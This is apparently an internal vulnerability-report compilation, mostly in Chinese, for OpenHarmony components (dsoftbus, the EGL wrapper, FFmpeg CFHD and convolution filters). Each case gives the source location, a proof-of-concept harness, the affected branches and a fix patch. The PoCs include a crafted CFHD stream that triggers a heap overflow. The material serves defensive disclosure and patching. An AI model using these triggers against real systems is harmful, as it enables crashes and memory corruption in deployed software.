 *     if (strncmp(compressCapa, TRUE_STRING_TAG, strlen(compressCapa)) == 0)
 * The compared length is taken from compressCapa (the peer's JSON value), not
 * from the constant "true". Any prefix of "true" (including the empty string,
 * where strncmp compares 0 bytes and returns 0) is therefore accepted as
 * "remote supports compression".
 *
 * Reachable from the device-info exchange: the peer's JSON field
 * "supportInfoCompress" is parsed by OptString (auth_session_json.c:2561) and
 * handed to SetCompressFlag (2562).
 *
 * This harness includes SetCompressFlag verbatim (extracted.inc). LnnGetLocalNodeInfo
 * and the NodeInfo shape are doubles (shim.h); IsFeatureSupport is the upstream
 * implementation. The local node is given BIT_INFO_COMPRESS so that the flag
 * value under test is the comparison result itself.
 *
 *   ./build.sh            trigger: prefixes "t","tr","tru","" -> support=1 (expected 0)
 *   ./build.sh control    "true" -> 1, "false" -> 0, both as expected
 */
#include "shim.h"

static NodeInfo g_localNode;

const NodeInfo *LnnGetLocalNodeInfo(void)
{
    return &g_localNode;
}

#include "extracted.inc"

static int run_one(const char *compressCapa, int show)
{
    bool flag = false;
    int expect = (strcmp(compressCapa, TRUE_STRING_TAG) == 0) ? 1 : 0;
    SetCompressFlag(compressCapa, &flag);
    if (show) {
        printf("input=\"%s\" actual_support=%d expected=%d  %s\n",
               compressCapa, (int)flag, expect,
               ((int)flag == expect) ? "ok" : "MISMATCH");
    }
    return ((int)flag != expect);
}

int main(int argc, char **argv)
{
    int control = (argc > 1 && strcmp(argv[1], "control") == 0);

    /* local node advertises BIT_INFO_COMPRESS: flag==1 iff the comparison says
     * the remote also supports it. */
    g_localNode.feature = (1ULL << (unsigned)BIT_INFO_COMPRESS);
    printf("[run] local feature=0x%llx (BIT_INFO_COMPRESS=%d set)\n",
           (unsigned long long)g_localNode.feature, (int)BIT_INFO_COMPRESS);

    if (control) {
        int bad = 0;
        bad += run_one("true", 1);
        bad += run_one("false", 1);
        printf("[run] control mismatches=%d\n", bad);
        return bad ? 1 : 0;
    }

    int mism = 0;
    mism += run_one("t", 1);
    mism += run_one("tr", 1);
    mism += run_one("tru", 1);
    mism += run_one("", 1);
    mism += run_one("true", 1);
    mism += run_one("false", 1);
    printf("[run] trigger mismatches=%d (prefixes of \"true\" flip the flag)\n", mism);
    return mism ? 1 : 0;
}

```

**PoC 使用方法**：
['bash tools/harness/repro/dsoftbus_compress_cmp/build.sh          # trigger -> 4 MISMATCH, exit 1', 'bash tools/harness/repro/dsoftbus_compress_cmp/build.sh control  # true/false ok, exit 0']

### 4. 影响分析

**影响的代码模块**：foundation/communication/dsoftbus

**影响的功能模块**：foundation/communication/dsoftbus · core/authentication/src

**影响的 OpenHarmony 版本分支**：

**分支判定（严格口径，仅计 branch_evidence）**
- v4.1: 🔴 affected（符号探测：该分支源码中漏洞函数/形态在位，行号级记录）
- v5.0: 🔴 affected（符号探测：该分支源码中漏洞函数/形态在位，行号级记录）
- v5.1: 🔴 affected（符号探测：该分支源码中漏洞函数/形态在位，行号级记录）
- v6.0: 🔴 affected（符号探测：该分支源码中漏洞函数/形态在位，行号级记录）
- v7.0: 🔴 affected（符号探测：该分支源码中漏洞函数/形态在位，行号级记录）
- master: 🔴 affected（运行实证：验证基线 8417d7b9d904 上运行复现；证据见第 3 节）

（本案例 6 分支：affected 6 = 运行实证 1 + 符号探测 5；not_affected 0；unknown 0）

**上游版本预测（风险线索，不代替分支证据）**
- [预测] v4.1: ？ 无上游版本信息，无法预测
- [预测] v5.0: ？ 无上游版本信息，无法预测
- [预测] v5.1: ？ 无上游版本信息，无法预测
- [预测] v6.0: ？ 无上游版本信息，无法预测
- [预测] v7.0: ？ 无上游版本信息，无法预测
- [预测] master: ？ 无上游版本信息，无法预测

### 5. 修复建议

改为等值比较 strcmp(compressCapa, TRUE_STRING_TAG) == 0，或与同文件 L717 一致用常量长度 strncmp(compressCapa, TRUE_STRING_TAG, strlen(TRUE_STRING_TAG)) == 0。见 cases/dsoftbus_compress_flag_prefix_cmp/patch.diff（镜像 patches/dsoftbus_compress_flag_prefix_cmp.patch）。

**修复补丁**（`patch.diff`）：
```diff
--- a/foundation/communication/dsoftbus/core/authentication/src/auth_session_json.c
+++ b/foundation/communication/dsoftbus/core/authentication/src/auth_session_json.c
@@ -2384,7 +2384,7 @@
         return;
     }
     bool isRemoteSupportCompress = false;
-    if (strncmp(compressCapa, TRUE_STRING_TAG, strlen(compressCapa)) == 0) {
+    if (strcmp(compressCapa, TRUE_STRING_TAG) == 0) {
         isRemoteSupportCompress = true;
     } else {
         isRemoteSupportCompress = false;

```

---

## egl_mesa_null_hook

### 1. 源码位置与内容

| 项目 | 值 |
|---|---|
| 组件 | foundation/graphic/graphic_2d |
| 源码文件 | foundation/graphic/graphic_2d/frameworks/opengl_wrapper/src/EGL/egl.cpp:20-48（OPENGL_WRAPPER_ENABLE_GL4 下 CALL_HOOK_API/CALL_HOOK_API_RET 的 mesa 分支直接调用 gWrapperHook.egl.api，无判空） |
| 关键行号 | [20, 79] |
| CVE 编号 | （新发现） |
| CWE 分类 | CWE-476 |

> 源码片段（`foundation/graphic/graphic_2d/frameworks/opengl_wrapper/src/EGL/egl.cpp:20-48（OPENGL_WRAPPER_ENABLE_GL4 下 CALL_HOOK_API/CALL_HOOK_API_RET 的 mesa 分支直接调用 gWrapperHook.egl.api，无判空）` 关键行号 [20, 79]，摘自案例目录 `source_snippet.txt`）：

```c
#include "egl_defs.h"
#include "wrapper_log.h"
#include "thread_private_data_ctl.h"

#ifdef OPENGL_WRAPPER_ENABLE_GL4
#undef CALL_HOOK_API
#define CALL_HOOK_API(api, ...)                                         \
    do {                                                                \
        bool eglCoreInitRet = OHOS::EglCoreInit();                      \
        if (eglCoreInitRet && OHOS::gWrapperHook.useMesa) {             \
            OHOS::gWrapperHook.egl.api(__VA_ARGS__);                    \
        } else if (eglCoreInitRet && OHOS::CheckEglWrapperApi(#api)) {  \
            OHOS::gWrapperHook.wrapper.api(__VA_ARGS__);                \
        } else {                                                        \
            WLOGE("%{public}s is invalid.", #api);                      \
        }                                                               \
    } while (0);                                                        \
}

#undef CALL_HOOK_API_RET
#define CALL_HOOK_API_RET(api, ...)                                     \
    do {                                                                \
        bool eglCoreInitRet = OHOS::EglCoreInit();                      \
        if (eglCoreInitRet && OHOS::gWrapperHook.useMesa) {             \
            return OHOS::gWrapperHook.egl.api(__VA_ARGS__);             \
        } else if (eglCoreInitRet && OHOS::CheckEglWrapperApi(#api)) {  \
            return OHOS::gWrapperHook.wrapper.api(__VA_ARGS__);         \
        } else {                                                        \
            WLOGE("%{public}s is invalid.", #api);                      \
            return 0;                                                   \
        }                                                               \
    } while (0);                                                        \
}
#else
#undef CALL_HOOK_API
#define CALL_HOOK_API(api, ...)                                         \
    do {                                                                \

```

### 2. 漏洞详细描述

在 OPENGL_WRAPPER_ENABLE_GL4 宏开启时，egl.cpp L22-48 的两个分发宏在 `eglCoreInitRet && OHOS::gWrapperHook.useMesa` 成立时直接执行 `OHOS::gWrapperHook.egl.api(__VA_ARGS__)` / `return ...egl.api(...)`，没有检查 api 函数指针是否为空（对比 GL stub 宏与 wrapper Impl 函数都有判空）。EglWrapperLoader::LoadEgl（egl_wrapper_loader.cpp:50-84）遍历 gEglApiNames，对每个入口先 dlsym 再 eglGetProcAddress，若二者都失败则令 `func = nullptr` 并 `*current++ = func`（L79），即 mesa 驱动缺失可选 EGL 入口（如 KHR/EXT 扩展）时表项为 NULL。之后任何进程调用该 EGL wrapper 入口都会在宏的 mesa 分支跳转空函数指针（pc=0x0）崩溃；GL4/GL-to-VK 设备上可被触发。上游 9c208058 在两个宏的 mesa 分支前置检查 `if (OHOS::gWrapperHook.egl.api)`，空时记日志并返回 0/继续。

**触发条件**：构建开启 OPENGL_WRAPPER_ENABLE_GL4，运行时 useMesa 为真（CheckIfEnableOpengl：环境变量 NEED_OPENGL=1 且系统参数 const.graphic.gl_to_vk_support=true）；mesa EGL 驱动（LIB_EGL_MESA_NAME）未导出被调用的 EGL 入口（如 eglCreateImageKHR 等可选扩展），使 gWrapperHook.egl.<api>==nullptr；随后调用该 EGL API。未在真实 GL-to-VK 设备上端到端触发。

**影响路径**：任意经 libEGL wrapper 调用的 EGL 入口（例如 eglCreateImageKHR，egl_hook_entries.in:148-149 生成）；EglWrapperLoader::LoadEgl（egl_wrapper_loader.cpp:50-84）把驱动缺失的入口存为 nullptr；EglCoreInit 开启 mesa 分支（egl_core.cpp:130 设置 useMesa=CheckIfEnableOpengl()，egl_core.cpp:34-44 要求 NEED_OPENGL=1 且 const.graphic.gl_to_vk_support 为真）

### 3. PoC 源代码

```c
/* Equivalent ASan harness for the EGL wrapper null function-pointer call on the
 * mesa/GL-to-VK path (CWE-476; calling an entry point a driver does not export).
 *
 * Case: egl_mesa_null_hook
 * Defect: foundation/graphic/graphic_2d/frameworks/opengl_wrapper/src/EGL/egl.cpp
 *   (本地 2026-12-10 快照，修复前)
 *   - L20-48 (OPENGL_WRAPPER_ENABLE_GL4): CALL_HOOK_API / CALL_HOOK_API_RET enter
 *     `OHOS::gWrapperHook.egl.api(...)` whenever `OHOS::gWrapperHook.useMesa` is true,
 *     without checking that the mesa dispatch slot is non-null.
 *   - EglWrapperLoader::LoadEgl stores nullptr for every egl entry point that
 *     dlsym/eglGetProcAddress cannot resolve, so calling such an API jumps through 0.
 *   - L74-80 + egl_hook_entries.in generate the 79 exported EGL entry wrappers.
 *
 * Upstream fix 9c208058 (2026-12-15): check `if (OHOS::gWrapperHook.egl.api)` in the
 * mesa branch; log and return 0 when the driver entry is missing.
 *
 *   ./repro control   mesa entry non-null -> returns sentinel 0x1234
 *   ./repro trigger   mesa entry null     -> ASan SEGV, call through null function pointer
 */
#include "shim.h"

namespace OHOS {
EglWrapperDispatchTable gWrapperHook;
}  // namespace OHOS

#include "extracted.inc"

#include <cstdio>
#include <cstring>

static EGLImageKHR StubCreateImageKHR(EGLDisplay, EGLContext, EGLenum, EGLClientBuffer,
    const EGLint *)
{
    fprintf(stderr, "[run] stub mesa eglCreateImageKHR invoked\n");
    return reinterpret_cast<EGLImageKHR>(static_cast<uintptr_t>(0x1234));
}

int main(int argc, char **argv)
{
    const bool control = (argc > 1 && strcmp(argv[1], "control") == 0);
    OHOS::gWrapperHook.useMesa = true; /* CheckIfEnableOpengl(): NEED_OPENGL=1 && gl_to_vk support */
    if (control) {
        OHOS::gWrapperHook.egl.eglCreateImageKHR = StubCreateImageKHR;
    } else {
        /* what LoadEgl stores when the mesa driver lacks eglCreateImageKHR */
        OHOS::gWrapperHook.egl.eglCreateImageKHR = nullptr;
    }
    fprintf(stderr, "[run] %s useMesa=%d eglCreateImageKHR=%p\n",
        control ? "control" : "trigger", OHOS::gWrapperHook.useMesa ? 1 : 0,
        reinterpret_cast<void *>(OHOS::gWrapperHook.egl.eglCreateImageKHR));
    fflush(stderr);

    EGLImageKHR image = eglCreateImageKHR(nullptr, nullptr, 0, nullptr, nullptr);
    fprintf(stderr, "[run] eglCreateImageKHR returned %p\n", reinterpret_cast<void *>(image));
    fflush(stderr);
    if (control) {
        bool ok = (image == reinterpret_cast<EGLImageKHR>(static_cast<uintptr_t>(0x1234)));
        fprintf(stderr, "[run] control %s\n", ok ? "PASS" : "FAIL");
        return ok ? 0 : 1;
    }
    return 0;
}

```

**PoC 使用方法**：
['bash tools/harness/repro/egl_mesa_null_hook/build.sh          # trigger -> ASan SEGV pc=0x0 via null mesa entry, exit 1', 'bash tools/harness/repro/egl_mesa_null_hook/build.sh control  # stub returns 0x1234, exit 0']

### 4. 影响分析

**影响的代码模块**：foundation/graphic/graphic_2d

**影响的功能模块**：foundation/graphic/graphic_2d · frameworks/opengl_wrapper/src/EGL

**影响的 OpenHarmony 版本分支**：

**分支判定（严格口径，仅计 branch_evidence）**
- v4.1: — not_affected（符号探测：该分支源码无该文件或漏洞符号）
- v5.0: — not_affected（符号探测：该分支源码无该文件或漏洞符号）
- v5.1: — not_affected（符号探测：该分支源码无该文件或漏洞符号）
- v6.0: 🔴 affected（符号探测：该分支源码中漏洞函数/形态在位，行号级记录）
- v7.0: 🔴 affected（符号探测：该分支源码中漏洞函数/形态在位，行号级记录）
- master: ✅ fixed（分支实证：该分支基线已含修复）

（本案例 6 分支：affected 2 = 符号探测 2；not_affected 3；unknown 0）

**上游版本预测（风险线索，不代替分支证据）**
- [预测] v4.1: ？ 无上游版本信息，无法预测
- [预测] v5.0: ？ 无上游版本信息，无法预测
- [预测] v5.1: ？ 无上游版本信息，无法预测
- [预测] v6.0: ？ 无上游版本信息，无法预测
- [预测] v7.0: ？ 无上游版本信息，无法预测
- [预测] master: ？ 无上游版本信息，无法预测

### 5. 修复建议

与上游 9c208058 一致：在 CALL_HOOK_API / CALL_HOOK_API_RET 的 useMesa 分支调用前检查 `if (OHOS::gWrapperHook.egl.api)`，为空时 WLOGE 并 return 0（void 分支仅记日志），与 GL stub 宏及 wrapper Impl 函数的判空保持同一语义；可进一步在 LoadEgl 记录缺失入口名单便于诊断。补丁见 cases/egl_mesa_null_hook/patch.diff（镜像 patches/egl_mesa_null_hook.patch）。

**修复补丁**（`patch.diff`）：
```diff
--- a/foundation/graphic/graphic_2d/frameworks/opengl_wrapper/src/EGL/egl.cpp
+++ b/foundation/graphic/graphic_2d/frameworks/opengl_wrapper/src/EGL/egl.cpp
@@ -23,7 +23,11 @@
     do {                                                                \
         bool eglCoreInitRet = OHOS::EglCoreInit();                      \
         if (eglCoreInitRet && OHOS::gWrapperHook.useMesa) {             \
-            OHOS::gWrapperHook.egl.api(__VA_ARGS__);                    \
+            if (OHOS::gWrapperHook.egl.api) {                           \
+                OHOS::gWrapperHook.egl.api(__VA_ARGS__);                \
+            } else {                                                    \
+                WLOGE("%{public}s is invalid.", #api);                  \
+            }                                                           \
         } else if (eglCoreInitRet && OHOS::CheckEglWrapperApi(#api)) {  \
             OHOS::gWrapperHook.wrapper.api(__VA_ARGS__);                \
         } else {                                                        \
@@ -37,7 +41,11 @@
     do {                                                                \
         bool eglCoreInitRet = OHOS::EglCoreInit();                      \
         if (eglCoreInitRet && OHOS::gWrapperHook.useMesa) {             \
-            return OHOS::gWrapperHook.egl.api(__VA_ARGS__);             \
+            if (OHOS::gWrapperHook.egl.api) {                           \
+                return OHOS::gWrapperHook.egl.api(__VA_ARGS__);         \
+            }                                                           \
+            WLOGE("%{public}s is invalid.", #api);                      \
+            return 0;                                                   \
         } else if (eglCoreInitRet && OHOS::CheckEglWrapperApi(#api)) {  \
             return OHOS::gWrapperHook.wrapper.api(__VA_ARGS__);         \
         } else {                                                        \

```

---

## ffmpeg_cfhd_transform2_width_oob

### 1. 源码位置与内容

| 项目 | 值 |
|---|---|
| 组件 | third_party/ffmpeg |
| 源码文件 | libavcodec/cfhd.c |
| 关键行号 | [969, 1010, 1032, 1033, 1034, 1035, 1036, 1037, 1038, 1052] |
| CVE 编号 | CVE-2026-70632 |
| CWE 分类 | CWE-787 |

> 源码片段（`libavcodec/cfhd.c` 关键行号 [969, 1010, 1032, 1033, 1034, 1035, 1036, 1037, 1038, 1052]，摘自案例目录 `source_snippet.txt`）：

```c
                dst_linesize = pic->linesize[act_plane];
            } else {
                dst_linesize = pic->linesize[act_plane] / 2;
            }

            if (lowpass_height > s->plane[plane].band[0][0].a_height || lowpass_width > s->plane[plane].band[0][0].a_width ||
                !highpass_stride || s->plane[plane].band[0][1].width > s->plane[plane].band[0][1].a_width ||
                lowpass_width < 3 || lowpass_height < 3) {
                av_log(avctx, AV_LOG_ERROR, "Invalid plane dimensions\n");
                ret = AVERROR(EINVAL);
                goto end;
            }

            av_log(avctx, AV_LOG_DEBUG, "Decoding level 1 plane %i %i %i %i\n", plane, lowpass_height, lowpass_width, highpass_stride);

            low    = s->plane[plane].subband[0];
            high   = s->plane[plane].subband[2];
            output = s->plane[plane].l_h[0];
            dsp->vert_filter(output, output_stride, low, lowpass_width, high, highpass_stride, lowpass_width, lowpass_height);

            low    = s->plane[plane].subband[1];
            high   = s->plane[plane].subband[3];
            output = s->plane[plane].l_h[1];

            dsp->vert_filter(output, output_stride, low, highpass_stride, high, highpass_stride, lowpass_width, lowpass_height);

            low    = s->plane[plane].l_h[0];
            high   = s->plane[plane].l_h[1];
            output = s->plane[plane].subband[0];
            dsp->horiz_filter(output, output_stride, low, output_stride, high, output_stride, lowpass_width, lowpass_height * 2);
            if (s->bpc == 12) {
                output = s->plane[plane].subband[0];
                for (i = 0; i < lowpass_height * 2; i++) {
                    for (j = 0; j < lowpass_width * 2; j++)
                        output[j] *= 4;

                    output += output_stride * 2;
                }
            }

            /* level 2 */
            lowpass_height  = s->plane[plane].band[1][1].height;
            output_stride   = s->plane[plane].band[1][1].a_width;
            lowpass_width   = s->plane[plane].band[1][1].width;
            highpass_stride = s->plane[plane].band[1][1].stride;

            if (lowpass_height > s->plane[plane].band[1][1].a_height || lowpass_width > s->plane[plane].band[1][1].a_width ||
                !highpass_stride || s->plane[plane].band[1][1].width > s->plane[plane].band[1][1].a_width ||
                lowpass_width < 3 || lowpass_height < 3) {

```

### 2. 漏洞详细描述

CFHD transform-2 output width (lowpass_width*2) is stream-controlled and unbounded by plane width; decode writes past the plane allocation — heap OOB write, triggerable during stream probing via a crafted AVI.

**触发条件**：带超宽 lowpass_width 的 CFHD transform-2 码流：cfhd.c:969/1010 两处平面尺寸校验未约束 lowpass_width*2 ≤ s->plane[plane].width，探测阶段即可触发堆越界写。

**影响路径**：产品用 ffmpeg 解复用/探测不可信媒体（CFHD 系码流）：攻击者提供构造码流即触发越界写，无需特权，应用自动处理不可信输入时无需用户交互。

### 3. PoC 源代码

```c
/*
 * CVE-2026-70632 运行验证 PoC 驱动 — third_party/ffmpeg CFHD transform-2
 * 输出宽度无界堆越界写
 *
 * 等价性：OH third_party_ffmpeg(0a0c4dd33c) 的 libavcodec/cfhd.c 与上游
 * n7.1.1 逐字节一致（case.json oh_source.equivalence），两份上游修复 diff
 * db05df9d/16b2049d 对 OH 检出 git apply --check 通过。上游修复主题即
 * "reject transform-2 output wider than the plane"，复现样本名
 * cfhd_transform2_output_width_oob.avi。
 *
 * 缺陷形态：level-2 重构块（cfhd.c:1032-1038）以 lowpass_width*2 的行宽
 * 写 subband[0]，而该级入口校验（:969/:1010 两处）缺少上游修复新增的
 * "lowpass_width * 2 > s->plane[plane].width" 约束（level-3 的同型校验
 * :1052 修复前即存在——三条校验不对称正是缺口证据）。
 *
 * 用法：
 *   ./poc_cfhd demo                 构造 tag-only 流演示维度记账路径
 *   ./poc_cfhd sample <file.avi>    解码上游样本（ASan 下观测 heap-buffer-overflow）
 *
 * 说明（如实申报）：tag-only 流不含 VLC 系数数据，无法驱动到重构写循环
 * （上游样本含系数数据）；故运行级观测以 sample 模式 + 上游样本为准，
 * demo 模式用于验证 tag 语义与尺寸记账路径（返回值/日志可回归）。样本
 * 名以上游修复 commit message 为准（cfhd_transform2_output_width_oob.avi）。
 * 判读：ASan 构建下 sample 模式 trigger 报 heap-buffer-overflow WRITE，
 *       应用所附 patch.diff（上游同型约束）后同输入返回 EINVAL 不越界。
 */
#include <stdio.h>
#include <stdlib.h>
#include <string.h>

#include "libavcodec/avcodec.h"
#include "libavutil/mem.h"

/* CFHDParam 标签值（cfhd.h enum CFHDParam） */
enum {
    TAG_FRAME_TYPE      = 19,
    TAG_IMAGE_WIDTH     = 20,
    TAG_IMAGE_HEIGHT    = 21,
    TAG_LOWPASS_SUBBAND = 25,
    TAG_NUM_LEVELS      = 26,
    TAG_LOWPASS_WIDTH   = 27,
    TAG_LOWPASS_HEIGHT  = 28,
    TAG_CHANNEL_COUNT   = 12,
    TAG_TRANSFORM_TYPE  = 10,
    TAG_SUBBAND_COUNT   = 14,
};

static void put_tag(uint8_t **p, uint16_t tag, uint16_t data)
{
    (*p)[0] = tag >> 8; (*p)[1] = tag & 0xff;
    (*p)[2] = data >> 8; (*p)[3] = data & 0xff;
    *p += 4;
}

int main(int argc, char **argv)
{
    if (argc < 2) { fprintf(stderr, "usage: %s demo | sample <file>\n", argv[0]); return 2; }

    const AVCodec *codec = avcodec_find_decoder(AV_CODEC_ID_CFHD);
    if (!codec) { fprintf(stderr, "cfhd decoder not built\n"); return 3; }
    AVCodecContext *ctx = avcodec_alloc_context3(codec);
    if (!ctx) return 4;
    if (avcodec_open2(ctx, codec, NULL) < 0) { fprintf(stderr, "open failed\n"); return 5; }

    AVPacket *packet = av_packet_alloc();
    AVFrame *frame = av_frame_alloc();
    int ret = -1;

    if (!strcmp(argv[1], "demo")) {
        /* tag-only 流：通道数/变换类型(2)/图像尺寸(小)/lowpass 尺寸(大)——
         * 维度记账到达 level-2 入口；无系数数据，重构循环不可达（见文件头说明） */
        uint8_t buf[256];
        uint8_t *p = buf;
        put_tag(&p, TAG_CHANNEL_COUNT, 3);
        put_tag(&p, TAG_TRANSFORM_TYPE, 2);
        put_tag(&p, TAG_FRAME_TYPE, 0);
        put_tag(&p, TAG_IMAGE_WIDTH, 16);
        put_tag(&p, TAG_IMAGE_HEIGHT, 16);
        put_tag(&p, TAG_LOWPASS_WIDTH, 24);   /* *2 = 48 > plane width 16 */
        put_tag(&p, TAG_LOWPASS_HEIGHT, 16);
        put_tag(&p, TAG_NUM_LEVELS, 3);
        put_tag(&p, TAG_SUBBAND_COUNT, 0);
        av_new_packet(packet, (int)(p - buf));
        memcpy(packet->data, buf, p - buf);
        ret = avcodec_send_packet(ctx, packet);
        printf("case=cfhd_demo send=%d ", ret);
        ret = avcodec_receive_frame(ctx, frame);
        printf("recv=%d（无系数数据，预期 clean 拒绝；越界写需上游样本系数流）\n", ret);
    } else if (argc == 3 && !strcmp(argv[1], "sample")) {
        uint8_t *data = NULL;
        size_t size = 0;
        FILE *f = fopen(argv[2], "rb");
        if (!f) { perror("fopen"); return 6; }
        fseek(f, 0, SEEK_END); size = ftell(f); fseek(f, 0, SEEK_SET);
        data = av_malloc(size);
        if (fread(data, 1, size, f) != size) { fclose(f); return 7; }
        fclose(f);
        /* 样本为 AVI：帧负载已剥离容器，此处直接送入解码器；
         * 容器路径请用 ffmpeg CLI：ffmpeg -i sample.avi -f null - （ASan 构建） */
        av_new_packet(packet, (int)size);
        memcpy(packet->data, data, size);
        ret = avcodec_send_packet(ctx, packet);
        printf("case=cfhd_sample send=%d\n", ret);
        while (ret >= 0) {
            ret = avcodec_receive_frame(ctx, frame);
            if (ret == EAGAIN || ret < 0) break;
            printf("case=cfhd_sample frame=%dx%d\n", frame->width, frame->height);
        }
        av_free(data);
    } else {
        fprintf(stderr, "usage: %s demo | sample <file>\n", argv[0]);
        return 2;
    }

    av_frame_free(&frame);
    av_packet_free(&packet);
    avcodec_free_context(&ctx);
    return 0;
}

```

**PoC 使用方法**：
源级三侧对照：a) 上游 db05df9d/16b2049d 修复 diff（上游样本名 cfhd_transform2_output_width_oob.avi）；b) OH 检出 cfhd.c:969/1010 均无 lowpass_width*2 校验（修复前形态）；c) 与上游 n7.1.1 逐字节一致、官方清单含 7.1.1，两 diff 对 OH 检出 git apply --check 通过。运行级路径：按样本构造码流 ASan 构建下观测越界写。

### 4. 影响分析

**影响的代码模块**：third_party/ffmpeg

**影响的功能模块**：third_party/ffmpeg · libavcodec

**影响的 OpenHarmony 版本分支**：

**分支判定（严格口径，仅计 branch_evidence）**
- v4.1: 🔴 affected（分支源码核验：该分支 raw 源码 sha256 固化且漏洞形态在位）
- v5.0: 🔴 affected（分支源码核验：该分支 raw 源码 sha256 固化且漏洞形态在位）
- v5.1: 🔴 affected（分支源码核验：该分支 raw 源码 sha256 固化且漏洞形态在位）
- v6.0: 🔴 affected（分支源码核验：该分支 raw 源码 sha256 固化且漏洞形态在位）
- v7.0: 🔴 affected（分支源码核验：该分支 raw 源码 sha256 固化且漏洞形态在位）
- master: 🔴 affected（源码实证：master 树三侧源码对照，未运行）

（本案例 6 分支：affected 6 = 源码实证 1 + 分支源码核验 5；not_affected 0；unknown 0）

**上游版本预测（风险线索，不代替分支证据）**
- [预测] v4.1: 🔴 预测可能受影响（上游范围覆盖该基线）
- [预测] v5.0: 🔴 预测可能受影响（上游范围覆盖该基线）
- [预测] v5.1: 🔴 预测可能受影响（上游范围覆盖该基线）
- [预测] v6.0: 🔴 预测可能受影响（上游范围覆盖该基线）
- [预测] v7.0: 🔴 预测可能受影响（上游范围覆盖该基线）
- [预测] master: 🔴 预测可能受影响（上游范围覆盖该基线）

### 5. 修复建议

回移上游修复 db05df9d / 16b2049d：在 cfhd.c level-2 入口（L969/L1010）增加 lowpass_width*2 <= s->plane[plane].width 校验（与 L1052 的 level-3 既有校验一致），在写 subband[0] 前拒绝超宽 transform-2 输出。补丁见 cases/ffmpeg_cfhd_transform2_width_oob/patch.diff（镜像 patches/ffmpeg_cfhd_transform2_width_oob.patch）。

**修复补丁**（`patch.diff`）：
```diff
diff --git a/libavcodec/cfhd.c b/libavcodec/cfhd.c
index 4d430e32efd94..128362ac62dcf 100644
--- a/libavcodec/cfhd.c
+++ b/libavcodec/cfhd.c
@@ -1224,7 +1224,7 @@ static int cfhd_decode(AVCodecContext *avctx, AVFrame *pic,
 
             if (lowpass_height > s->plane[plane].band[4][1].a_height || lowpass_width > s->plane[plane].band[4][1].a_width ||
                 !highpass_stride || s->plane[plane].band[4][1].width > s->plane[plane].band[4][1].a_width ||
-                lowpass_width < 3 || lowpass_height < 3) {
+                lowpass_width < 3 || lowpass_height < 3 || lowpass_width * 2 > s->plane[plane].width) {
                 av_log(avctx, AV_LOG_ERROR, "Invalid plane dimensions\n");
                 ret = AVERROR(EINVAL);
                 goto end;
@@ -1345,7 +1345,7 @@ static int cfhd_decode(AVCodecContext *avctx, AVFrame *pic,
 
             if (lowpass_height > s->plane[plane].band[4][1].a_height || lowpass_width > s->plane[plane].band[4][1].a_width ||
                 s->plane[plane].band[4][1].width > s->plane[plane].band[4][1].a_width ||
-                lowpass_width < 3 || lowpass_height < 3) {
+                lowpass_width < 3 || lowpass_height < 3 || lowpass_width * 2 > s->plane[plane].width) {
                 av_log(avctx, AV_LOG_ERROR, "Invalid plane dimensions\n");
                 ret = AVERROR(EINVAL);
                 goto end;

```

---

## ffmpeg_convolution_setup_oob

### 1. 源码位置与内容

| 项目 | 值 |
|---|---|
| 组件 | third_party/ffmpeg |
| 源码文件 | third_party/ffmpeg/libavfilter/convolution.h:68-80（setup_3x3 FFABS+fold 负偏移形态） |
| 关键行号 | — |
| CVE 编号 | CVE-2026-90815 |
| CWE 分类 | CWE-125 |

> 源码片段：见 `third_party/ffmpeg/libavfilter/convolution.h:68-80（setup_3x3 FFABS+fold 负偏移形态）`（关键行号 —）。源码级证据记录：树内 libavfilter/convolution.h setup_3x3（L68-80）与 vf_convolution.c filter_slice（L616-641）均为修复前形态：avpriv_mirror 0 命中（两文件合计）、left=FFMIN(radius,sizew) 裁剪 0 命中；FFABS+fold 镜像在 w/h 小于核尺寸时产生 2*w-1-xoff 负值（如 w=1、i%3=2 时 =-1）→ c[i]=src+负偏移越界读；param_init 无宽/高≥核尺寸守卫。同族 setup_5x5/7x7/row/column 同形态（上游 c4846316 一并修）。

### 2. 漏洞详细描述

FFmpeg convolution 族滤镜（convolution/sobel/prewitt/roberts/scharr 等）处理宽/高小于卷积核尺寸的小帧时，setup_3x3 等函数的边界镜像计算（xoff >= w ? 2*w-1-xoff）产生负偏移，c[i] = src + 负偏移 → 越界读（CVE-2026-90815，上游 eca698e9/c4846316 修复）。

**触发条件**：输入帧宽/高小于卷积核尺寸（如 2x2 帧的 chroma 平面 w=1，经任何走 setup_3x3 的 convolution 族滤镜）；setup 的边界镜像计算 2*w-1-xoff 产生负偏移 → src+负偏移越界读；filter_slice 的 sizew-2*radius 亦可为负。

**影响路径**：应用侧经 libavfilter filtergraph 对小尺寸帧应用 convolution/sobel 类滤镜。OH 产品滤镜集合（crop/transpose/vflip/hflip）不含该族，产品内不可达；仅自定义构建或第三方直接使用 libavfilter 时可达。影响为越界读。

### 3. PoC 源代码

```c
/*
 * CVE-2026-90815 源码级验证 PoC — third_party/ffmpeg vf_convolution.c
 * setup_3x3 / filter_slice 小帧越界读（CWE-125）
 *
 * 缺陷：libavfilter/convolution.h setup_3x3（同族 setup_5x5/7x7/row/column）
 * 的边界镜像计算：
 *     xoff = FFABS(x + ((i % 3) - 1));
 *     xoff = xoff >= w ? 2 * w - 1 - xoff : xoff;
 * 当 w（平面宽）小于核尺寸（w=1、2 而 radius=1/2/3）时，
 * 2*w - 1 - xoff 产生负值 → c[i] = src + 负偏移 → 越界读。
 * filter_slice（vf_convolution.c L617-630）同样有
 *     s->filter[plane](dst + yoff + xoff, sizew - 2 * radius, ...)
 * sizew < 2*radius 时第三参数为负。param_init 无任何
 * "宽/高 ≥ 核尺寸" 守卫，小帧直接进入。
 *
 * 上游修复（n7.1.4 回移对，2026-02-24/25）：
 *   - eca698e916f3（cherry-pick 自 e24b9820b46）：filter_slice 补
 *     left = FFMIN(radius, sizew) / right = FFMAX(left, sizew-radius) 裁剪；
 *   - c484631634b（cherry-pick 自 8970658472d1）：五个 setup 函数改用
 *     avpriv_mirror(xoff, w-1) 替代 FFABS+fold。
 * 等价性：OH third_party_ffmpeg（基线 n7.1.1）两文件均修复前形态
 * （avpriv_mirror 0 命中、left/right FFMIN 0 命中，2026-12-21 实测）。
 *
 * 本案为源码级（source_verified）：未做运行级 PoC。理由（如实）：
 *   1) convolution 族滤镜（convolution/sobel/prewitt/roberts/scharr/kirsch）
 *      不在 OH 产品滤镜集合（ohos_config.sh 仅 enable crop,transpose,
 *      vflip,hflip；产品 libohosffmpeg.z.so 注册的 ff_vf_* 恰为这 4 个，
 *      nm 实测），产品可达性未建立；
 *   2) 重建库验证需把 convolution 滤镜加进 ASan 构建并构造小帧
